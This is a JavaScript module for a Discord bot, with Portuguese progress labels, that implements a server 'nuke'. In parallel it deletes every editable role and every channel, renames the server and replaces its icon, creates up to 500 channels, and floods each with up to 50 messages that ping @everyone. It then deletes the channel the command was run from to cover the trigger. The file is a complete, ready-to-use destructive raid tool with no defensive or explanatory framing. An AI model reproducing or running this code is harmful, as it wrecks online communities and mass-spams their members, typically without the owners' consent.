const { ChannelType, Routes } = require('discord.js');

function stats() {
  return { channels: 0, categories: 0, roles: 0, created: 0, messages: 0, failures: 0 };
}

function semaphore(limit) {
  let active = 0;
  const waiting = [];

  return {
    async acquire() {
      if (active < limit) {
        active += 1;
        return;
      }
      await new Promise((resolve) => waiting.push(resolve));
    },
    release() {
      const next = waiting.shift();
      if (next) next();
      else active -= 1;
    }
  };
}

async function pool(items, limit, worker) {
  if (!items.length) return;

  let cursor = 0;
  const size = Math.min(limit, items.length);

  await Promise.all(Array.from({ length: size }, async () => {
    while (cursor < items.length) {
      const index = cursor;
      cursor += 1;
      await worker(items[index], index);
    }
  }));
}

async function executeNuke(client, guild, settings, options = {}) {
  const { sourceChannelId = null, onProgress = () => {} } = options;
  const concurrency = Math.min(30, Math.max(1, Number(options.concurrency) || 10));
  const messageConcurrency = Math.min(40, Math.max(1, Number(options.messageConcurrency) || 12));
  const createConcurrency = Math.min(5, concurrency);
  const modules = settings.modules;
  const result = stats();
  const startedAt = Date.now();

  const report = (label) => onProgress({ label, stats: result });
  const fail = () => {
    result.failures += 1;
  };

  const content = modules.messages ? settings.messageContent.trim().slice(0, 2000) : '';
  const perChannel = Math.min(50, Math.max(1, Number(settings.messageCount) || 1));
  const channelName = settings.channelName.trim() || 'canal';
  const channelCount = Math.min(500, Math.max(1, Number(settings.channelCount) || 1));
  const messageSlots = semaphore(messageConcurrency);
  const created = [];
  const sends = [];

  function queueChannel(channel) {
    sends.push((async () => {
      for (let index = 0; index < perChannel; index += 1) {
        await messageSlots.acquire();

        try {
          await client.rest.post(Routes.channelMessages(channel.id), {
            body: {
              content,
              allowed_mentions: { parse: ['everyone', 'roles', 'users'] }
            }
          });
          result.messages += 1;
        } catch {
          fail();
        } finally {
          messageSlots.release();
        }

        report('mensagens');
      }
    })());
  }

  async function createChannel() {
    try {
      const channel = await guild.channels.create({
        name: channelName,
        type: ChannelType.GuildText
      });

      created.push(channel);
      result.created += 1;

      if (content) queueChannel(channel);
    } catch {}

    report('criando canais');
  }

  const jobs = [];

  if (modules.name && settings.serverName.trim()) {
    jobs.push(guild.setName(settings.serverName.trim().slice(0, 100)).catch(fail));
  }

  if (modules.icon && settings.iconUrl.trim()) {
    jobs.push(guild.setIcon(settings.iconUrl.trim()).catch(fail));
  }

  if (modules.roles) {
    const roles = [...guild.roles.cache.values()].filter((role) =>
      role.id !== guild.id && !role.managed && role.editable
    );

    jobs.push(pool(roles, concurrency, async (role) => {
      try {
        await role.delete('painel');
        result.roles += 1;
      } catch {
        fail();
      }
      report('cargos');
    }));
  }

  if (modules.channels) {
    const channels = [...guild.channels.cache.values()]
      .filter((channel) => channel.id !== sourceChannelId);

    jobs.push(pool(channels, concurrency, async (channel) => {
      const isCategory = channel.type === ChannelType.GuildCategory;

      try {
        await channel.delete('painel');
        if (isCategory) result.categories += 1;
        else result.channels += 1;
      } catch {
        fail();
      }
      report('canais');
    }));
  }

  if (modules.create) {
    jobs.push(pool(
      Array.from({ length: channelCount }, (_, index) => index),
      createConcurrency,
      createChannel
    ));
  }

  await Promise.all(jobs);

  if (modules.create && created.length < channelCount) {
    report('recriando canais');

    await pool(
      Array.from({ length: channelCount - created.length }, (_, index) => index),
      createConcurrency,
      createChannel
    );
  }

  if (modules.create) {
    result.failures += Math.max(0, channelCount - created.length);
  }

  if (!modules.create && content) {
    const targets = [...guild.channels.cache.values()]
      .filter((channel) => channel.type === ChannelType.GuildText && channel.id !== sourceChannelId);

    for (const channel of targets) queueChannel(channel);
    report('mensagens');
  }

  await Promise.all(sends);

  if (modules.channels && sourceChannelId) {
    report('limpeza');

    try {
      const channel = guild.channels.cache.get(sourceChannelId);
      if (channel) await channel.delete('painel');
      result.channels += 1;
    } catch {
      fail();
    }
  }

  return { stats: result, elapsed: Date.now() - startedAt };
}

module.exports = { executeNuke, stats };
